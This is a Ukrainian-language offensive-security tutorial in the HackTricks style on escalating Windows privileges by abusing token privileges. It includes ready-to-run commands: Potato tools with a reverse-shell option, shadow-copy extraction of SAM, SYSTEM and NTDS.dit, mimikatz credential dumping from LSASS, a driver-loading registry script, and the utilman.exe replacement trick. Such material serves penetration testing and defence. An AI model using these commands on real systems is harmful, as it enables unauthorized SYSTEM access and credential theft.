# <span class="translation-source-anchor" id="abusing-tokens"></span>Зловживання токенами

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>Токени

Якщо ви **не знаєте, що таке токени доступу Windows** , прочитайте цю сторінку, перш ніж продовжити:


{{#ref}}
access-tokens.md
{{#endref}}

**Можливо, ви зможете підвищити привілеї, зловживаючи токенами, які вже маєте.**

### SeImpersonatePrivilege

Цей привілей дає процесу змогу видати себе за інший процес (але не створювати токен), якщо він може отримати дескриптор цього токена. Привілейований токен можна отримати від служби Windows (DCOM), спонукавши її пройти NTLM-автентифікацію проти експлойту, що згодом дасть змогу виконати процес із привілеями SYSTEM.<sup>[[2]](#references)</sup> Цей примітив можна експлуатувати за допомогою таких інструментів, як [JuicyPotato](https://github.com/ohpe/juicy-potato), [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (для роботи якого WinRM має бути вимкнено), [SweetPotato](https://github.com/CCob/SweetPotato) і [PrintSpoofer](https://github.com/itm4n/PrintSpoofer).

Вебзастосунок, доступний лише через loopback-інтерфейс, може бути окремою зачіпкою для примусового спонукання до автентифікації, якщо локальний користувач може звернутися до автентифікованої кінцевої точки, яка надсилає запит на URL-адресу, вибрану викликачем, від імені користувача з вищими привілеями. Перевірте авторизацію кінцевої точки та обмеження URL-адрес, фактичну ідентичність вихідного клієнта й поведінку автентифікації, а також те, чи може цей клієнт звернутися до прослуховувача, контрольованого користувачем із нижчими привілеями. Самої лише наявності ввімкненого `SeImpersonatePrivilege`, прослуховувача IIS або параметра для отримання даних із URL-адреси недостатньо, щоб підтвердити наявність привілейованого токена чи шляху підвищення привілеїв. Проводьте цю перевірку пасивно; не надсилайте запити для примусового спонукання до автентифікації під час переліку. Див. документацію Microsoft щодо [імперсонізації клієнта](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) та [ідентичності пулу програм IIS](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities).

Примітки для сучасних фахівців:

- **JuicyPotato — застарілий інструмент**: у Windows 10 1809+ / Server 2019+ віддавайте перевагу **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato**, або **PrintSpoofer** — залежно від того, які інтерфейси RPC/COM досі доступні.
- Якщо ви скомпрометували службу, що працює від імені **`LOCAL SERVICE`** або **`NETWORK SERVICE`** , і `whoami /priv` показує **відфільтрований токен** без `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege`, спершу відновіть **типовий набір привілеїв** облікового запису (наприклад, за допомогою **FullPowers**), а потім знову спробуйте інструменти сімейства Potato.<sup>[[3]](#references)</sup>
- Деякі новіші форки зручніші для фахівців, ніж оригінальні інструменти. Наприклад, **SigmaPotato** додає рефлексивне виконання та виконання в пам’яті, а також сумісність із сучасними версіями Windows, тоді як **PrintNotifyPotato** зловживає службою COM PrintNotify і часто стає у пригоді, коли класичний шлях через Spooler вимкнено.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

Цей привілей дуже схожий на **SeImpersonatePrivilege**: для отримання привілейованого токена він використовує **той самий метод** .\
Потім цей привілей дає змогу **призначити первинний токен** новому або призупиненому процесу. Маючи привілейований токен імперсоналізації, можна створити первинний токен (DuplicateTokenEx).\
За допомогою токена можна створити **новий процес** за допомогою «CreateProcessAsUser» або створити призупинений процес і **встановити токен** (зазвичай неможливо змінити первинний токен запущеного процесу).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

Якщо цей токен увімкнено, можна використовувати **KERB_S4U_LOGON** , щоб отримати **токен імперсоналізації** для будь-якого іншого користувача, не знаючи його облікових даних, **додати довільну групу** (адміністраторів) до токена, встановити **рівень цілісності** токена на «**середній**» і призначити цей токен **поточному потоку** (SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

Цей привілей змушує систему **надавати повний доступ для читання** до будь-якого файлу (лише для операцій читання). Його використовують для **читання хешів паролів локальних облікових записів адміністратора** з реєстру, після чого за допомогою таких інструментів, як «**psexec**» або «**wmiexec**», можна скористатися хешем (техніка Pass-the-Hash). Однак ця техніка не працює за двох умов: якщо обліковий запис локального адміністратора вимкнено або якщо діє політика, що забирає адміністративні права в локальних адміністраторів під час віддаленого підключення.<sup>[[2]](#references)</sup>\
На практиці найнадійніший вбудований робочий процес зазвичай такий: **VSS + `robocopy /b`**: створіть або відкрийте тіньову копію, а потім скопіюйте `SAM`/`SYSTEM` або `NTDS.dit` у **режимі резервного копіювання**, що дає змогу обійти ACL файлів.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

Ви можете **зловживати цим привілеєм** за допомогою:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- виконавши інструкції **IppSec** у [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- Або, як описано в розділі **підвищення привілеїв за допомогою Backup Operators** :


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

Цей привілей надає **доступ на запис** до будь-якого системного файлу незалежно від списку контролю доступу (ACL) цього файлу. Він відкриває численні можливості для підвищення привілеїв, зокрема дає змогу **змінювати служби**, виконувати DLL Hijacking і задавати **налагоджувачі** за допомогою параметрів Image File Execution Options, а також застосовувати інші методи.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege — це потужний дозвіл, особливо корисний, коли користувач може імперсонувати токени, а також за відсутності SeImpersonatePrivilege. Ця можливість залежить від здатності імперсонувати токен, що представляє того самого користувача, і рівень цілісності якого не перевищує рівня цілісності поточного процесу.<sup>[[2]](#references)</sup>

**Ключові моменти:**

- **Імперсонація без SeImpersonatePrivilege:** За певних умов SeCreateTokenPrivilege можна використати для підвищення привілеїв (EoP), імперсонуючи токени.
- **Умови імперсонації токена:** Для успішної імперсонації цільовий токен має належати тому самому користувачеві, а його рівень цілісності має бути не вищим за рівень цілісності процесу, який виконує імперсонацію.
- **Створення та змінення токенів імперсонації:** Користувачі можуть створити токен імперсонації та розширити його, додавши SID привілейованої групи (ідентифікатор безпеки).

### SeLoadDriverPrivilege

Цей привілей дає процесу змогу **завантажувати та вивантажувати драйвери пристроїв** , створивши запис реєстру з певними значеннями `ImagePath` і `Type`. Оскільки прямий доступ на запис до `HKLM` (HKEY_LOCAL_MACHINE) обмежений, натомість можна використовувати `HKCU` (HKEY_CURRENT_USER). Однак потрібен певний шлях, щоб ядро розпізнало запис `HKCU` як конфігурацію драйвера.<sup>[[2]](#references)</sup>

Сучасний спосіб використання в атаках зазвичай полягає в **BYOVD** (принеси власний вразливий драйвер): завантажити **підписаний, але вразливий** драйвер ядра, а потім скористатися його IOCTL, щоб вимкнути засоби захисту або отримати виконання коду в ядрі. Пам’ятайте, що в новіших збірках Windows 11/Server **список заблокованих уразливих драйверів Microsoft** та/або **HVCI/Цілісність пам’яті** часто виводять з ладу старі публічні ланцюжки атак, тож класичні приклади на кшталт `szkg64.sys` більше не є надійними в усіх випадках.

Цей шлях — `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`, де `<RID>` — відносний ідентифікатор поточного користувача. У `HKCU` потрібно створити весь цей шлях і встановити два значення:<sup>[[2]](#references)</sup>

- `ImagePath` — шлях до бінарного файла, який потрібно виконати
- `Type` зі значенням `SERVICE_KERNEL_DRIVER` (`0x00000001`).

**Порядок дій:**

1. Використовуйте `HKCU` замість `HKLM`, оскільки доступ на запис обмежений.
2. Створіть шлях `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` у `HKCU`, де `<RID>` — відносний ідентифікатор поточного користувача.
3. Установіть для `ImagePath` шлях до бінарного файла, який потрібно виконати.
4. Призначте для `Type` значення `SERVICE_KERNEL_DRIVER` (`0x00000001`).

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

Інші способи зловживання цим привілеєм — на сторінці [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

Цей привілей схожий на **SeRestorePrivilege**. Його основне призначення — дозволяти процесу **отримувати право власності на об’єкт**, обходячи потребу в явному дискреційному доступі завдяки наданню прав доступу WRITE_OWNER. Процес передбачає спершу отримання права власності на потрібний розділ реєстру для запису, а потім зміну DACL, щоб дозволити операції запису.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

Цей привілей дає змогу **налагоджувати інші процеси**, зокрема читати й записувати їхню пам’ять. З ним можна застосовувати різні стратегії впровадження коду в пам’ять, здатні обходити більшість антивірусних рішень і засобів запобігання вторгненням на хості.<sup>[[2]](#references)</sup>

У сучасних версіях Windows пам’ятайте, що `SeDebugPrivilege` зазвичай достатньо, щоб відкрити **незахищені системні процеси** й дублювати їхні токени, але це **не** гарантує доступ до **LSASS**. Якщо ввімкнено **RunAsPPL / Захист LSA** , незахищені процеси не можуть читати пам’ять LSASS або впроваджувати в нього код, навіть за наявності `SeDebugPrivilege`. У такому разі викрадіть токен з іншого системного процесу без PPL або скористайтеся обходом PPL/BYOVD, а не розраховуйте на те, що спрацює `procdump`. Приклад повного копіювання токена з використанням `SeDebugPrivilege` і `SeImpersonatePrivilege` див. на [цій сторінці](sedebug-+-seimpersonate-copy-token.md).

#### <span class="translation-source-anchor" id="dump-memory"></span>Дамп пам’яті

Щоб **зняти дамп пам’яті процесу**, можна скористатися [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) з [пакета SysInternals](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite). Зокрема, це може стосуватися процесу **підсистемної служби локального центру безпеки (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** , який відповідає за зберігання облікових даних користувача після успішного входу користувача в систему.

Потім цей дамп можна завантажити в mimikatz, щоб отримати паролі:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

Раніше збережений читабельний дамп LSASS може бути доступний, навіть якщо поточний обліковий запис не має дозволу на зняття дампа з активного захищеного процесу. Розглядайте файл дампа або архів із подібною назвою лише як зачіпку: перевірте доступ і вміст, а потім з’ясуйте, чи залишаються дійсними будь-які отримані облікові дані та чи надають вони доступ із вищими привілеями. Самі лише назви файлів не доводять, що архів містить дамп або що облікові дані можна повторно використати.

#### <span class="translation-source-anchor" id="rce"></span>Віддалене виконання коду (RCE)

Якщо ви хочете отримати оболонку `NT SYSTEM`, можна скористатися:

- [**Експлойт SeDebugPrivilege (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**PoC для SeDebugPrivilege (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (скрипт PowerShell)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

Це право (виконання завдань з обслуговування томів) може забезпечувати привілейовані операції з томами, але саме по собі не гарантує доступу до дескриптора необробленого тому для читання або довільного доступу до файлів. Важливими залишаються ACL пристрою, стан маркера доступу, версія Windows і запитувана операція. Дозволена операція керування томом натомість може змінити ACL файлової системи; це операція зі зміною даних, яка потенційно впливає на весь том. На вузлі центру сертифікації зловживання сертифікатами також потребує доступу до придатного до використання матеріалу закритого ключа, а для файлів, захищених EFS, усе одно потрібен авторизований ключ розшифрування або відновлення. Докладні передумови наведено нижче.<sup>[[5]](#references)</sup>

Докладніше про методи та засоби пом’якшення наслідків:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>Перевірка привілеїв

```
whoami /priv
```

Маркери доступу, позначені як **Disabled** , зазвичай можна ввімкнути, тож часто можна зловживати як привілеями _Enabled_ , так і _Disabled_ .

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>Увімкнути всі маркери доступу

Якщо у вас є вимкнені привілеї, для ввімкнення всіх маркерів доступу можна скористатися скриптом [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1):

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

Або **скриптом** , вбудованим у цей [**допис**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/).

## <span class="translation-source-anchor" id="table"></span>Таблиця

Повна шпаргалка з привілеїв маркера доступна за посиланням [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin), нижче наведено лише короткий перелік прямих способів скористатися привілеєм, щоб отримати сеанс адміністратора або прочитати конфіденційні файли.<sup>[[1]](#references)</sup>

| Привілей                  | Вплив      | Інструмент                    | Шлях виконання                                                                                                                                                                                                                                                                                                                                     | Примітки                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Адміністратор**_ | Сторонній інструмент          | _«Це дозволило б користувачеві підміняти маркери доступу й підвищувати привілеї до рівня NT SYSTEM за допомогою таких інструментів, як potato.exe, rottenpotato.exe та juicypotato.exe»_                                                                                                                                                                                                      | Дякую [Aurélien Chalot](https://twitter.com/Defte_) за оновлення. Незабаром спробую переформулювати це у вигляді більш практичної інструкції.                                                                                                                                                                                         |
| **`SeBackup`**             | **Загроза**  | _**Вбудовані команди**_ | Читання конфіденційних файлів за допомогою `robocopy /b` або спеціальних засобів копіювання з підтримкою SeBackup.                                                                                                                                                                                                                                                                 | <p>- Чудово підходить для `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit` і, часом, `%WINDIR%\MEMORY.DMP`.<br><br>- `robocopy` зручний, але спеціалізовані командлети/API SeBackup часто гнучкіші для роботи з заблокованими або відкритими файлами.</p>                                                                                                   |
| **`SeCreateToken`**        | _**Адміністратор**_ | Сторонній інструмент          | Створення довільного маркера доступу, зокрема з правами локального адміністратора, за допомогою `NtCreateToken`.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Адміністратор**_ | **PowerShell**          | Дублюйте маркер SYSTEM **не-PPL** або створіть дамп пам’яті незахищеного процесу.                                                                                                                                                                                                                                                                 | <p>Якщо ввімкнено RunAsPPL/захист LSA, дамп LSASS зазвичай блокується.</p><p>Скрипт доступний на [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**Адміністратор**_ | Сторонній інструмент          | Використання **сімейства Potato** / підміни через іменований канал для запуску від імені SYSTEM (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato` тощо).                                                                                                                                                                                    | <p>Найпрактичніше — для облікових записів служб, таких як IIS APPPOOL, MSSQL, заплановані завдання, або в будь-якому контексті, де вже є `SeImpersonatePrivilege`.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Адміністратор**_ | Сторонній інструмент          | <p>1. Завантажте підписаний, але вразливий драйвер ядра (BYOVD)<br>2. Використайте IOCTL-коди драйвера для читання/запису в пам’ять ядра, вимкнення засобів безпеки або підвищення прав до SYSTEM<br><br>Також цей привілей можна використати для вивантаження драйверів, пов’язаних із безпекою, за допомогою <code>fltMC</code> вбудованої команди, наприклад <code>fltMC sysmondrv</code></p>                     | <p>Старіші загальнодоступні драйвери, такі як <code>szkg64.sys</code>, дедалі частіше блокуються в сучасних версіях Windows за допомогою списку заблокованих вразливих драйверів / HVCI.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Адміністратор**_ | **PowerShell**          | <p>1. Запустіть PowerShell/ISE із наявним привілеєм SeRestore.<br>2. Увімкніть привілей за допомогою <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>).<br>3. Перейменуйте utilman.exe на utilman.old<br>4. Перейменуйте cmd.exe на utilman.exe<br>5. Заблокуйте консоль і натисніть Win+U</p> | <p>Деякі антивірусні програми можуть виявити цю атаку.</p><p>Альтернативний спосіб передбачає заміну двійкових файлів служб у «Program Files» із використанням того самого привілею</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Адміністратор**_ | _**Вбудовані команди**_ | <p>1. <code>takeown.exe /f "%windir%\system32"</code><br>2. <code>icacls.exe "%windir%\system32" /grant "%username%":F</code><br>3. Перейменуйте cmd.exe на utilman.exe<br>4. Заблокуйте консоль і натисніть Win+U</p>                                                                                                                                       | <p>Деякі антивірусні програми можуть виявити цю атаку.</p><p>Альтернативний спосіб передбачає заміну двійкових файлів служб у «Program Files» із використанням того самого привілею.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Адміністратор**_ | Сторонній інструмент          | <p>Маніпулюйте токенами, щоб отримати права локального адміністратора. Може знадобитися SeImpersonate.</p><p>Потребує перевірки.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [gtworek/Priv2Admin — шляхи підвищення прав адміністратора за допомогою привілеїв Windows](https://github.com/gtworek/Priv2Admin)
- [2] [Зловживання привілеями токенів для локального підвищення прав](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n — Поверніть мені мої привілеї!. Будь ласка?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft — Robocopy (`/b` режим резервного копіювання обходить перевірки ACL файлів/папок)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft — Виконання завдань із обслуговування томів (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf — HTB: Certificate (SeManageVolumePrivilege → викрадення ключа ЦС → Golden Certificate)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
